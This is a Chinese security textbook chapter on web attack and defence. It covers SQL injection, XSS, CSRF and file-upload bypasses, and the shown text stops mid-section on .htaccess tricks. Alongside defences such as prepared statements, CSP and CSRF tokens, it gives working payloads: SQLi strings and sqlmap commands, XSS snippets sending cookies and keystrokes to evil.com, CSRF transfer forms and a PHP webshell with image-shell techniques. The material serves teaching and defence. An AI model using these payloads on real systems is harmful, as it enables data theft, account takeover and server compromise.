---
title: "Web 安全攻防"
author: AXFCVD
difficulty: ⭐⭐⭐⭐
type: 系统应用型
prerequisites: "第3章（信息收集与侦察）、第6章（漏洞分析与利用）、第8章（后渗透与横向移动）"
file_size: 74368 bytes
last_updated: 2026-06-21
---
# 第9章 Web安全攻防

> **难度：** ⭐⭐⭐⭐ | **类型：** 系统应用型 | **前置：** 第3章（信息收集与侦察）、第6章（漏洞分析与利用）、第8章（后渗透与横向移动）
>
> Web应用是企业面向互联网的核心窗口，也是攻击者最频繁接触的攻击面。据OWASP Top 10统计，注入攻击、失效的访问控制、加密机制失效等Web漏洞长期占据安全威胁榜首。本章从红队视角系统讲解Web安全的核心攻防技术，涵盖SQL注入、XSS、CSRF、文件上传、命令注入、SSRF、逻辑漏洞等关键领域，并通过综合实战演练将各漏洞串联利用，帮助读者建立完整的Web攻击思维链。

**本章学习目标：**

- 理解SQL注入的原理、分类与自动化利用，掌握预编译等防御方案
- 掌握XSS三种类型的攻击手法与CSP防护策略
- 理解CSRF攻击原理及Token/SameSite等防御机制
- 熟悉文件上传漏洞的多种绕过技巧与安全防御方案
- 掌握OS命令注入、eval注入与RCE链构造方法
- 理解SSRF漏洞的内网探测与协议利用手法
- 识别并利用常见逻辑漏洞（越权、支付篡改、验证码绕过）
- 能够在综合实战中串联多种漏洞完成攻破

---
## 引子：Equifax事件——一个未修补的漏洞毁掉1.47亿人的隐私

2017年9月，美国三大征信机构之一Equifax宣布，约1.47亿人的个人信息被泄露，包括姓名、社保号、出生日期、住址甚至驾照号码。调查发现，攻击者利用的是Apache Struts框架中一个已知的命令注入漏洞（CVE-2017-5638）。这个漏洞的补丁早在两个月前就已经发布，但Equifax的团队没有及时更新。

一个Web应用的漏洞，影响了将近半个美国人口。更讽刺的是，Equifax的安全团队在漏洞公开后的76天里都没能完成修复。Web安全不只是"找SQL注入"那么简单——它关乎补丁管理、安全开发生命周期、以及对攻击面的持续监控。本章将带你从攻防两端全面理解Web安全。

---

## 本章你将学到

- SQL注入、XSS、CSRF等经典Web漏洞的原理与利用技术
- 文件上传、命令注入、SSRF等高危漏洞的攻击手法与防御
- 逻辑漏洞（越权、支付篡改等）的识别与利用
- OWASP Top 10漏洞体系与Web应用安全加固方案

---


## 9.1 一张表单引发的数据泄露——SQL注入的破坏力

### 9.1.1 从一个真实事件说起

2019年某电商平台被曝出严重的数据泄露事件，超过1亿用户的个人信息（姓名、手机号、收货地址、订单记录）在暗网上被打包出售。事后调查显示，攻击者仅通过网站首页的一个普通搜索框，利用SQL注入漏洞就获取了整个数据库的访问权限。

这不是个例。从2008年的Heartland Payment Systems（1.3亿信用卡数据泄露），到2015年的TalkTalk（15万用户数据泄露），再到2019年的Capital One（1亿用户数据泄露），SQL注入一直是导致大规模数据泄露的头号元凶。

### 9.1.2 SQL注入的本质

SQL注入（SQL Injection，简称SQLi）的根本原因是**应用程序将用户输入直接拼接到SQL语句中执行**，而没有进行充分的验证和过滤。

考虑以下典型场景：

```
用户在搜索框输入: iPhone 15
后端生成的SQL语句: SELECT * FROM products WHERE name LIKE '%iPhone 15%'
```

这看起来完全正常。但如果用户输入的是：

```
' OR 1=1 --
后端生成的SQL语句: SELECT * FROM products WHERE name LIKE '%' OR 1=1 --%'
```

`OR 1=1`使条件永远为真，`--`注释掉后续语句，结果返回了所有商品数据。这就是最基本的SQL注入。

### 9.1.3 SQL注入的危害等级

SQL注入的破坏力远超一般人的想象：

| 危害等级 | 具体表现 | 影响范围 |
|---------|---------|---------|
| **数据泄露** | 读取数据库中的敏感数据（用户信息、密码哈希、银行卡号） | 数据库所有表 |
| **数据篡改** | 修改数据库记录（篡改订单价格、提升用户权限） | 业务逻辑完整性 |
| **数据删除** | 执行DROP TABLE等破坏性操作 | 数据可用性 |
| **权限提升** | 通过数据库特性获取操作系统权限 | 整台服务器 |
| **横向渗透** | 利用数据库作为跳板访问内网其他系统 | 内网安全边界 |
| **持久化后门** | 向数据库写入WebShell或创建后门账号 | 长期控制 |

### 9.1.4 SQL注入的分类体系

根据注入参数类型和数据回显方式，SQL注入可分为以下类别：

**按参数类型分：**
- **数字型注入：** 参数为整数，如 `id=1`，注入点在 `WHERE id=1`
- **字符型注入：** 参数为字符串，如 `name='admin'`，需要先闭合引号
- **搜索型注入：** 使用LIKE模糊匹配，如 `LIKE '%keyword%'`

**按数据回显分：**
- **显注型（Union-based）：** 页面直接显示查询结果
- **报错型（Error-based）：** 页面显示数据库错误信息
- **布尔盲注（Boolean-based blind）：** 通过页面返回差异判断
- **时间盲注（Time-based blind）：** 通过响应延迟判断
- **堆叠查询（Stacked queries）：** 可执行多条SQL语句

**按注入位置分：**
- GET参数注入
- POST参数注入
- Cookie注入
- HTTP Header注入（User-Agent、Referer、X-Forwarded-For等）

---

## 9.2 SQL注入攻防

### 9.2.1 手工注入：联合查询注入

联合查询注入是最直接的SQL注入方式，适用于页面有数据回显的场景。

**Step 1：判断注入点**

```bash
# 数字型判断
http://target.com/page?id=1 AND 1=1    # 页面正常
http://target.com/page?id=1 AND 1=2    # 页面异常（无数据或报错）

# 字符型判断
http://target.com/page?id=1' AND '1'='1    # 页面正常
http://target.com/page?id=1' AND '1'='2    # 页面异常
```

**Step 2：确定字段数（ORDER BY）**

```bash
http://target.com/page?id=1 ORDER BY 1    # 正常
http://target.com/page?id=1 ORDER BY 2    # 正常
http://target.com/page?id=1 ORDER BY 3    # 正常
http://target.com/page?id=1 ORDER BY 4    # 报错 → 字段数为3
```

**Step 3：确定回显位置**

```bash
http://target.com/page?id=-1 UNION SELECT 1,2,3
# 页面显示2和3 → 这两个位置可以回显数据
```

**Step 4：提取数据库信息**

```bash
# 获取数据库版本和当前数据库名
?id=-1 UNION SELECT 1,version(),database()

# 获取所有数据库名
?id=-1 UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata

# 获取指定数据库的所有表名
?id=-1 UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema='target_db'

# 获取指定表的所有列名
?id=-1 UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'

# 提取数据
?id=-1 UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users
```

### 9.2.2 手工注入：报错注入

当页面不直接回显数据但会显示错误信息时，可利用报错注入。

**常用报错函数：**

```sql
-- extractvalue() (MySQL 5.1+)
?id=1 AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))

-- updatexml() (MySQL 5.1+)
?id=1 AND updatexml(1,concat(0x7e,(SELECT version()),0x7e),1)

-- floor() 报错
?id=1 AND (SELECT 1 FROM (SELECT count(*),concat(version(),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)

-- exp() 报错 (MySQL 5.5之前)
?id=1 AND exp(~(SELECT * FROM (SELECT version())a))
```

**注意：** `extractvalue()`和`updatexml()`的报错信息长度限制为32个字符，需要配合`substr()`或`limit`分段提取。

### 9.2.3 手工注入：布尔盲注

当页面没有数据回显也没有错误信息，只有正常/异常两种状态时使用布尔盲注。

```bash
# 判断数据库名长度
?id=1 AND length(database())=8    # 返回正常 → 数据库名长度为8

# 逐字符判断数据库名
?id=1 AND ascii(substr(database(),1,1))=115    # 's'
?id=1 AND ascii(substr(database(),2,1))=101    # 'e'
?id=1 AND ascii(substr(database(),3,1))=99     # 'c'
# 使用二分法加速：115 → 先试>100，再试>110，再试>114...

# 判断表的数量
?id=1 AND (SELECT count(table_name) FROM information_schema.tables WHERE table_schema=database())=5

# 逐字符提取表名
?id=1 AND ascii(substr((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),1,1))=117
```

**布尔盲注优化技巧：**
- 使用二分法（Binary Search）减少请求次数，从128次降到约7次/字符
- 使用正则匹配：`regexp '^a'` 或 `like 'a%'`
- 利用位运算加速：`ascii(substr(...,1,1)) & 128 > 0`

### 9.2.4 手工注入：时间盲注

当页面没有任何变化（正常/异常返回相同内容）时，只能通过时间延迟判断。

```bash
# 基本时间盲注
?id=1 AND IF(1=1, sleep(5), 0)    # 延迟5秒 → 条件为真
?id=1 AND IF(1=2, sleep(5), 0)    # 无延迟 → 条件为假

# 提取数据
?id=1 AND IF(ascii(substr(database(),1,1))>100, sleep(5), 0)

# 使用BENCHMARK替代sleep（某些环境sleep被禁用）
?id=1 AND IF(1=1, BENCHMARK(10000000, SHA1('test')), 0)
```

**时间盲注优化：**
- 设置合理的延迟时间（3-5秒），太短容易误判，太长效率低
- 使用二分法减少总耗时
- 注意网络延迟的影响，可多次验证同一条件

### 9.2.5 SQLMap自动化注入

SQLMap是目前最强大的自动化SQL注入工具，支持几乎所有数据库类型和注入技术。

**基本用法：**

```bash
# 检测URL参数注入
sqlmap -u "http://target.com/page?id=1" --batch

# 检测POST参数注入
sqlmap -u "http://target.com/login" --data="username=admin&password=123" --batch

# 使用Cookie注入（需登录后操作）
sqlmap -u "http://target.com/profile" --cookie="session=abc123; token=xyz" --batch

# 使用HTTP Header注入
sqlmap -u "http://target.com/" --headers="X-Forwarded-For: 1*" --batch
# 星号(*)标记注入点

# 使用请求文件（从Burp Suite导出）
sqlmap -r request.txt --batch
```

**数据库操作：**

```bash
# 获取所有数据库
sqlmap -u "http://target.com/page?id=1" --dbs

# 获取指定数据库的所有表
sqlmap -u "http://target.com/page?id=1" -D target_db --tables

# 获取指定表的列
sqlmap -u "http://target.com/page?id=1" -D target_db -T users --columns

# 导出数据
sqlmap -u "http://target.com/page?id=1" -D target_db -T users -C username,password --dump

# 一次性导出整库
sqlmap -u "http://target.com/page?id=1" -D target_db --dump-all
```

**高级选项：**

```bash
# 指定注入技术（U=Union, E=Error, B=Boolean, T=Time, S=Stacked）
sqlmap -u "http://target.com/page?id=1" --technique=BE

# 指定数据库类型
sqlmap -u "http://target.com/page?id=1" --dbms=mysql

# 绕过WAF的Tamper脚本
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment,between,randomcase

# 设置代理（隐藏真实IP或配合Burp分析）
sqlmap -u "http://target.com/page?id=1" --proxy="http://127.0.0.1:8080"

# 获取操作系统Shell
sqlmap -u "http://target.com/page?id=1" --os-shell

# 获取数据库交互Shell
sqlmap -u "http://target.com/page?id=1" --sql-shell
```

**常用Tamper脚本：**

| 脚本名 | 功能 | 适用场景 |
|--------|------|---------|
| `space2comment` | 空格替换为`/**/` | 绕过空格过滤 |
| `between` | `>`替换为`BETWEEN` | 绕过比较运算符过滤 |
| `randomcase` | 随机大小写 | 绕过大小写敏感过滤 |
| `charencode` | URL编码 | 绕过关键字检测 |
| `base64encode` | Base64编码 | 绕过明文检测 |
| `apostrophemask` | 单引号替换为UTF-8 | 绕过引号过滤 |
| `halfversionedmorekeywords` | MySQL注释包裹关键字 | 绕过关键字黑名单 |
| `space2plus` | 空格替换为`+` | 绕过空格过滤 |

### 9.2.6 防御方案：预编译与参数化查询

**预编译（Prepared Statement）是防御SQL注入最有效的方案。**

核心思想：**将SQL语句的结构和数据分开处理**，数据部分不会被当作SQL代码执行。

**PHP（PDO）示例：**

```php
// ❌ 危险的写法：直接拼接
$sql = "SELECT * FROM users WHERE username = '" . $username . "'";
$result = $conn->query($sql);

// ✅ 安全的写法：预编译
$stmt = $conn->prepare("SELECT * FROM users WHERE username = :username");
$stmt->bindParam(':username', $username);
$stmt->execute();
$result = $stmt->fetchAll();
```

**Java（JDBC）示例：**

```java
// ❌ 危险的写法
String sql = "SELECT * FROM users WHERE username = '" + username + "'";
Statement stmt = conn.createStatement();
ResultSet rs = stmt.executeQuery(sql);

// ✅ 安全的写法：预编译
String sql = "SELECT * FROM users WHERE username = ?";
PreparedStatement pstmt = conn.prepareStatement(sql);
pstmt.setString(1, username);
ResultSet rs = pstmt.executeQuery();
```

**Python（SQLAlchemy）示例：**

```python
# ❌ 危险的写法
query = f"SELECT * FROM users WHERE username = '{username}'"
cursor.execute(query)

# ✅ 安全的写法：参数化查询
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))

# ✅ 使用ORM（最安全）
user = session.query(User).filter(User.username == username).first()
```

**其他防御措施：**

```python
# 1. 输入验证（白名单）
def validate_id(value):
    if not value.isdigit():
        raise ValueError("Invalid ID")
    return int(value)

# 2. 最小权限原则
# 数据库账号只授予必要的权限，禁止GRANT、FILE等危险权限
# GRANT SELECT ON target_db.* TO 'app_user'@'localhost';

# 3. 错误信息脱敏
# 不要将详细数据库错误信息返回给用户
try:
    cursor.execute(query)
except Exception as e:
    logger.error(f"Database error: {e}")  # 记录到日志
    return "系统繁忙，请稍后重试"  # 返回通用错误

# 4. WAF部署
# 使用ModSecurity、云WAF等拦截常见SQL注入特征
```

---

## 9.3 XSS攻防

### 9.3.1 XSS概述

跨站脚本攻击（Cross-Site Scripting，XSS）是指攻击者将恶意脚本代码注入到Web页面中，当其他用户浏览该页面时，恶意脚本在用户浏览器中执行。

XSS的本质是**信任用户输入，未对输出进行适当的编码或过滤**。

### 9.3.2 反射型XSS

反射型XSS（Reflected XSS）是最常见的XSS类型，恶意脚本通过URL参数传递，服务器将其"反射"回页面。

**攻击流程：**

```
1. 攻击者构造恶意URL:
   http://target.com/search?q=<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>

2. 攻击者通过钓鱼邮件/社工将URL发送给受害者

3. 受害者点击URL，服务器将恶意脚本反射到页面

4. 受害者浏览器执行恶意脚本，Cookie被发送到攻击者服务器
```

**实际案例：**

```html
<!-- 搜索功能的反射型XSS -->
<!-- URL: http://target.com/search?q=test -->
<!-- 页面输出: <p>搜索结果: test</p> -->

<!-- 攻击URL: http://target.com/search?q=<img src=x onerror=alert(1)> -->
<!-- 页面输出: <p>搜索结果: <img src=x onerror=alert(1)></p> -->
<!-- 浏览器执行onerror中的JavaScript -->
```

**窃取Cookie的Payload：**

```html
<!-- 方法1：通过Image标签 -->
<script>new Image().src='http://evil.com/log?c='+document.cookie</script>

<!-- 方法2：通过fetch -->
<script>fetch('http://evil.com/log',{method:'POST',body:document.cookie})</script>

<!-- 方法3：重定向 -->
<script>location.href='http://evil.com/log?c='+btoa(document.cookie)</script>

<!-- 方法4：创建隐藏iframe -->
<iframe src="http://evil.com/log?c='+document.cookie" style="display:none"></iframe>
```

### 9.3.3 存储型XSS

存储型XSS（Stored XSS）是最危险的XSS类型，恶意脚本被永久存储在服务器（数据库、文件等）中，所有访问受影响页面的用户都会执行恶意代码。

**典型场景：**
- 论坛帖子/评论
- 用户资料（昵称、签名、头像URL）
- 留言板
- 在线编辑器内容

**攻击示例（论坛评论注入）：**

```html
<!-- 攻击者在评论中提交以下内容 -->
<script>
// 窃取所有访问该帖子用户的Cookie
var data = {
    cookie: document.cookie,
    url: location.href,
    ua: navigator.userAgent,
    time: new Date().toISOString()
};
fetch('https://evil.com/collect', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(data)
});
</script>

<!-- 或者更隐蔽的方式：注入到正常评论中 -->
正常的评论内容<img src=x onerror="(function(){var s=document.createElement('script');s.src='http://evil.com/hook.js';document.body.appendChild(s)})()">
```

**存储型XSS的危害放大效应：**
- 无需社工，自动影响所有访问者
- 可用于蠕虫传播（如MySpace的Samy蠕虫）
- 可用于大规模水坑攻击
- 持久化控制，直到被清除

### 9.3.4 DOM型XSS

DOM型XSS（DOM-based XSS）的特殊之处在于**恶意代码不经过服务器**，完全在客户端通过JavaScript操作DOM触发。

**典型漏洞代码：**

```html
<!-- 前端JavaScript直接使用URL参数 -->
<script>
// 从URL hash中获取参数并直接写入DOM
var name = location.hash.substring(1);
document.getElementById('greeting').innerHTML = 'Hello, ' + name;
</script>

<!-- 攻击URL: http://target.com/page#<img src=x onerror=alert(document.cookie)> -->
```

**常见的危险DOM操作：**

```javascript
// ❌ 危险：innerHTML直接写入
element.innerHTML = userInput;

// ❌ 危险：document.write
document.write('<p>' + userInput + '</p>');

// ❌ 危险：eval执行
eval(userInput);

// ❌ 危险：jQuery.html()
$('#output').html(userInput);

// ❌ 危险：outerHTML
element.outerHTML = userInput;

// ❌ 危险：直接操作href（javascript:伪协议）
location.href = userInput;  // userInput = "javascript:alert(1)"
```

**DOM型XSS的检测难点：**
- 传统WAF无法检测（数据不经过服务器）
- 需要分析客户端JavaScript代码
- 需要追踪从Source（数据源）到Sink（危险操作）的数据流

**常见Source和Sink对照表：**

| Source（数据源） | Sink（危险操作） |
|-----------------|----------------|
| `location.hash` | `innerHTML` |
| `location.search` | `document.write()` |
| `document.referrer` | `eval()` |
| `window.name` | `setTimeout()`/`setInterval()` |
| `localStorage` | `element.src` |
| `postMessage` | `$.html()` |

### 9.3.5 XSS的高级利用

**1. 键盘记录器：**

```javascript
document.onkeypress = function(e) {
    new Image().src = 'http://evil.com/keylog?k=' + e.key + '&t=' + Date.now();
};
```

**2. 钓鱼攻击（修改登录表单）：**

```javascript
// 替换真实登录表单的action
document.forms[0].action = 'http://evil.com/phish';
// 或者注入一个假的登录弹窗
document.body.innerHTML += '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:white;z-index:9999"><center><h2>会话已过期，请重新登录</h2><form action="http://evil.com/phish"><input name="user" placeholder="用户名"><input name="pass" type="password" placeholder="密码"><button>登录</button></form></center></div>';
```

**3. 内网扫描（通过XSS探测内网）：**

```javascript
// 利用受害者浏览器扫描内网
function scan(ip) {
    var img = new Image();
    img.onload = function() {
        fetch('http://evil.com/report?ip=' + ip + '&status=open');
    };
    img.src = 'http://' + ip + ':8080/favicon.ico';
}
['192.168.1.1','192.168.1.2','192.168.1.100'].forEach(scan);
```

**4. BeEF（Browser Exploitation Framework）集成：**

```html
<!-- 注入BeEF的hook脚本 -->
<script src="http://attacker:3000/hook.js"></script>
<!-- 之后可通过BeEF控制台对受害者浏览器执行各种操作 -->
```

### 9.3.6 CSP防护策略

Content Security Policy（CSP）是防御XSS最有效的浏览器安全机制之一。

**CSP的基本使用：**

```nginx
# Nginx配置CSP
add_header Content-Security-Policy "
    default-src 'self';
    script-src 'self' 'unsafe-inline' 'unsafe-eval' https://cdn.example.com;
    style-src 'self' 'unsafe-inline';
    img-src 'self' data: https:;
    font-src 'self' https://fonts.gstatic.com;
    connect-src 'self' https://api.example.com;
    frame-src 'none';
    object-src 'none';
    base-uri 'self';
    form-action 'self';
";
```

**CSP常用指令：**

| 指令 | 作用 | 推荐配置 |
|------|------|---------|
| `default-src` | 默认策略 | `'self'` |
| `script-src` | JavaScript来源 | `'self'`（禁止inline和eval） |
| `style-src` | CSS来源 | `'self' 'unsafe-inline'` |
| `img-src` | 图片来源 | `'self' data: https:` |
| `connect-src` | AJAX/WebSocket | `'self'` |
| `frame-src` | iframe来源 | `'none'` |
| `report-uri` | 违规报告地址 | 配合CSP报告平台使用 |

**CSP绕过技术（了解以更好地防御）：**

```bash
# 1. JSONP端点绕过script-src 'self'
<script src="https://target.com/api/jsonp?callback=alert(1)//"></script>

# 2. base标签劫持（影响相对路径的script）
<base href="http://evil.com/">
<script src="script.js"></script>  # 加载http://evil.com/script.js

# 3. 利用AngularJS的ng-指令（CSP允许unsafe-eval时）
<div ng-app ng-click="$event.view.alert(1)">

# 4. 利用CDN上已有的库
<script src="https://cdn.jsdelivr.net/npm/..."></script>

# 5. DOM Clobbering
<a id="defaultSrc" href="http://evil.com"></a>
```

### 9.3.7 XSS防御综合方案

```javascript
// 1. 输出编码（最重要的防御手段）

// HTML实体编码
function escapeHtml(text) {
    var map = {
        '&': '&amp;', '<': '&lt;', '>': '&gt;',
        '"': '&quot;', "'": '&#039;'
    };
    return text.replace(/[&<>"']/g, function(m) { return map[m]; });
}

// 2. JavaScript编码（用于JS上下文）
function escapeJs(text) {
    return text.replace(/\\/g, '\\\\')
               .replace(/'/g, "\\'")
               .replace(/"/g, '\\"')
               .replace(/\n/g, '\\n')
               .replace(/\r/g, '\\r');
}

// 3. URL编码（用于href属性）
function escapeUrl(text) {
    return encodeURIComponent(text);
}

// 4. 使用textContent替代innerHTML
element.textContent = userInput;  // 安全，不解析HTML

// 5. DOMPurify库（推荐）
// <script src="https://cdn.jsdelivr.net/npm/dompurify/dist/purify.min.js"></script>
var clean = DOMPurify.sanitize(dirty);
element.innerHTML = clean;

// 6. HTTPOnly Cookie（防止JS读取Cookie）
// Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict

// 7. 输入验证（白名单）
function validateInput(input) {
    return /^[a-zA-Z0-9\s]{1,100}$/.test(input);
}
```

---

## 9.4 CSRF攻防

### 9.4.1 CSRF攻击原理

跨站请求伪造（Cross-Site Request Forgery，CSRF）是一种利用用户已认证状态，诱骗用户浏览器发送伪造请求的攻击方式。

**攻击原理：**

```
前提条件：
1. 用户已登录目标网站（浏览器保存了Cookie）
2. 目标网站依赖Cookie进行身份验证
3. 目标网站没有CSRF防护机制

攻击流程：
1. 用户登录银行网站 http://bank.com（浏览器保存了session Cookie）
2. 用户在不退出银行的情况下访问恶意网站 http://evil.com
3. 恶意网站页面包含自动发起的请求（如隐藏的表单/图片）
4. 浏览器自动携带 bank.com 的Cookie发送请求
5. 银行服务器验证Cookie合法，执行转账操作
```

### 9.4.2 CSRF攻击实现

**1. GET型CSRF（最简单）：**

```html
<!-- 恶意网站中的代码 -->
<!-- 如果银行用GET请求转账 -->
<img src="http://bank.com/transfer?to=attacker&amount=10000">

<!-- 或者使用自动跳转 -->
<script>
window.location = "http://bank.com/transfer?to=attacker&amount=10000";
</script>
```

**2. POST型CSRF（自动提交表单）：**

```html
<!-- 隐藏表单自动提交 -->
<body onload="document.getElementById('csrf-form').submit()">
<form id="csrf-form" action="http://bank.com/transfer" method="POST" style="display:none">
    <input name="to" value="attacker_account">
    <input name="amount" value="10000">
</form>
</body>

<!-- 或者使用JavaScript -->
<script>
var form = document.createElement('form');
form.action = 'http://bank.com/transfer';
form.method = 'POST';
form.innerHTML = '<input name="to" value="attacker"><input name="amount" value="10000">';
document.body.appendChild(form);
form.submit();
</script>
```

**3. 利用XMLHttpRequest（需要CORS配合）：**

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open('POST', 'http://bank.com/transfer', true);
xhr.withCredentials = true;  // 携带Cookie
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('to=attacker&amount=10000');
</script>
```

### 9.4.3 Token防御机制

**CSRF Token是防御CSRF最广泛使用的方案。**

**原理：**
服务器在渲染表单时生成一个随机Token，嵌入到表单的隐藏字段中。用户提交表单时，服务器验证Token是否匹配。

```python
# Python Flask示例
from flask import Flask, session, request, abort
import secrets

app = Flask(__name__)
app.secret_key = 'your-secret-key'

@app.route('/transfer', methods=['GET'])
def transfer_form():
    # 生成CSRF Token
    token = secrets.token_hex(32)
    session['csrf_token'] = token
    return f'''
    <form method="POST" action="/transfer">
        <input type="hidden" name="csrf_token" value="{token}">
        <input name="to" placeholder="收款人">
        <input name="amount" placeholder="金额">
        <button type="submit">转账</button>
    </form>
    '''

@app.route('/transfer', methods=['POST'])
def transfer():
    # 验证CSRF Token
    token = request.form.get('csrf_token')
    if not token or token != session.get('csrf_token'):
        abort(403, 'CSRF token验证失败')
    
    # 执行转账逻辑
    to = request.form['to']
    amount = request.form['amount']
    # ... 业务逻辑 ...
    return '转账成功'
```

**Token生成的安全要求：**
- 使用密码学安全的随机数生成器（如`secrets`模块、`openssl_random_pseudo_bytes`）
- Token长度至少32字节
- 每次请求或每个会话更换Token
- Token不可预测，不可被猜测

### 9.4.4 SameSite Cookie

SameSite Cookie是现代浏览器提供的CSRF防护机制，通过限制Cookie在跨站请求中的发送行为来防御CSRF。

**三种SameSite值：**

```
Set-Cookie: session=abc123; SameSite=Strict
```

| 值 | 行为 | 适用场景 |
|---|------|---------|
| `Strict` | 完全禁止跨站发送Cookie | 安全性最高，但影响用户体验（从外部链接点击进入需重新登录） |
| `Lax` | 允许顶层GET导航发送Cookie | **Chrome 80+的默认值**，平衡安全与体验 |
| `None` | 允许跨站发送Cookie（必须配合Secure） | 需要跨站场景（如第三方嵌入），最不安全 |

```python
# Python设置SameSite Cookie
response.set_cookie(
    'session',
    value=session_id,
    httponly=True,       # 禁止JS读取
    secure=True,         # 仅HTTPS
    samesite='Lax',      # SameSite策略
    max_age=3600,        # 过期时间
    path='/'
)
```

### 9.4.5 其他CSRF防御措施

```python
# 1. 检查Referer/Origin头
def check_referer(request):
    referer = request.headers.get('Referer', '')
    origin = request.headers.get('Origin', '')
    allowed = ['https://bank.com']
    
    if not any(referer.startswith(h) for h in allowed) and \
       origin not in allowed:
        abort(403)

# 2. 自定义请求头（XMLHttpRequest防护）
# AJAX请求添加自定义头，CSRF无法通过简单HTML触发自定义头
# 前端：
# xhr.setRequestHeader('X-Requested-With', 'XMLHttpRequest');
# 后端验证该头存在

# 3. 双重Cookie验证
# 前端读取Cookie中的token值，放入请求参数中
# 后端同时验证Cookie中的token和请求参数中的token
```

---

## 9.5 文件上传漏洞

### 9.5.1 文件上传漏洞概述

文件上传漏洞是指Web应用在处理用户上传的文件时，未对文件类型、内容、大小等进行充分验证，导致攻击者可以上传恶意文件（如WebShell），从而获得服务器控制权。

**危害：**
- 上传WebShell获取服务器命令执行权限
- 上传恶意脚本实现XSS攻击
- 上传恶意文件覆盖系统文件
- 利用文件解析漏洞触发其他攻击

### 9.5.2 基本上传绕过：前端验证绕过

**最简单的绕过——前端JavaScript验证：**

```javascript
// 前端验证代码（可被轻易绕过）
function checkFile(file) {
    var ext = file.name.split('.').pop().toLowerCase();
    var allowedExts = ['jpg', 'png', 'gif'];
    if (allowedExts.indexOf(ext) === -1) {
        alert('只允许上传图片文件！');
        return false;
    }
    return true;
}
```

**绕过方法：**

```bash
# 方法1：直接禁用JavaScript
# 浏览器设置 → 禁用JavaScript

# 方法2：使用Burp Suite拦截修改
# 1. 将shell.php重命名为shell.jpg通过前端验证
# 2. 使用Burp拦截请求，将文件名改回shell.php

# 方法3：直接发送POST请求（绕过前端）
curl -F "file=@shell.php" http://target.com/upload
```

### 9.5.3 绕过技巧：扩展名绕过

**后端通常通过黑名单或白名单验证文件扩展名。**

**黑名单绕过：**

```bash
# 1. 大小写绕过
shell.Php    # 如果黑名单只检查小写
shell.PHP    # 混合大小写
shell.pHp    # 不规则大小写

# 2. 双扩展名绕过
shell.php.jpg    # Apache某些版本会解析第一个扩展名
shell.jpg.php    # 如果只检查最后一个扩展名
shell.php.php1   # 利用不常见的PHP扩展名

# 3. 特殊扩展名绕过（PHP）
shell.php3      # PHP 3
shell.php4      # PHP 4
shell.php5      # PHP 5
shell.phtml     # PHP模板文件
shell.pht       # PHP文件
shell.phps       # PHP源码
shell.phps      # PHP源码
shell.phar      # PHP归档文件
shell.inc       # 包含文件

# 4. 点号和空格绕过（Windows）
shell.php.      # 末尾加点（Windows自动去掉）
shell.php       # 末尾加空格
shell.php. .    # 点+空格

# 5. ::$DATA绕过（Windows NTFS特性）
shell.php::$DATA  # Windows会忽略::$DATA部分
```

### 9.5.4 绕过技巧：MIME类型绕过

**后端检查Content-Type头：**

```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg              ← 修改此行为合法MIME类型

<?php system($_GET['cmd']); ?>
------WebKitFormBoundary--
```

**常见合法MIME类型：**

| 文件类型 | MIME类型 |
|---------|---------|
| JPEG图片 | `image/jpeg` |
| PNG图片 | `image/png` |
| GIF图片 | `image/gif` |
| PDF文档 | `application/pdf` |
| ZIP文件 | `application/zip` |

**使用Burp Suite修改：**
1. 上传一个正常的.jpg文件，记录其Content-Type
2. 上传shell.php，在Burp拦截中将Content-Type修改为`image/jpeg`

### 9.5.5 绕过技巧：%00截断

**%00截断（Null Byte Injection）适用于以下场景：**
- PHP版本 < 5.3.4（magic_quotes_gpc = Off）
- 应用使用文件名拼接方式存储上传文件

```bash
# 原理
# 后端逻辑: upload_path = "/var/www/uploads/" + filename
# 上传文件名: shell.php%00.jpg
# 实际存储: /var/www/uploads/shell.php（%00截断后面的内容）

# 利用方式
# POST参数中使用%00
filename=shell.php%00.jpg

# 或在路径中使用%00
POST /upload?path=../uploads/shell.php%00 HTTP/1.1
# 后端拼接: ../uploads/shell.php%00 + .jpg = ../uploads/shell.php
```

### 9.5.6 绕过技巧：文件内容检测绕过

**当后端检测文件内容（如检查文件头、图片尺寸）时：**

```bash
# 1. 文件头伪造（添加合法文件头）
# GIF89a是GIF文件的魔术字节
GIF89a
<?php system($_GET['cmd']); ?>

# 在二进制层面：
# 前6字节: 47 49 46 38 39 61 (GIF89a)
# 后续: PHP代码

# 2. 图片马（将PHP代码隐藏在图片中）
# 方法一：使用copy命令
copy /b normal.jpg + shell.php shell_image.jpg

# 方法二：使用exiftool注入
exiftool -Comment='<?php system($_GET["cmd"]); ?>' normal.jpg

# 方法三：使用编辑器在图片末尾追加PHP代码

# 3. 利用文件包含漏洞配合图片马
# 如果存在LFI漏洞，可以包含上传的图片马
http://target.com/include.php?file=../uploads/shell_image.jpg
```

### 9.5.7 绕过技巧：二次渲染绕过

**二次渲染是指服务器在上传后重新生成图片（如缩放、压缩），可能会破坏注入的代码。**

```bash
# 绕过方法：在渲染后仍然保留的区域注入代码

# 对于GIF文件：
# 1. 上传正常GIF，下载服务器渲染后的版本
# 2. 对比两个文件，找到未被修改的区域
# 3. 在该区域注入PHP代码

# 对于PNG文件：
# 可在PLTE块或IDAT块中注入代码
# 需要构造特殊的PNG结构

# 对于JPG文件：
# 使用jpg_payload工具
# 在DQT（量化表）区域注入代码
```

### 9.5.8 绕过技巧：.htaccess和.user.ini

```bash
# 1. .htaccess绕过（Apache）
# 上传.htaccess文件，将.jpg文件解析为PHP
# .htaccess内容：
AddType application/x-httpd-php .jpg

# 或者使用更灵活的方式：
<FilesMatch "shell">
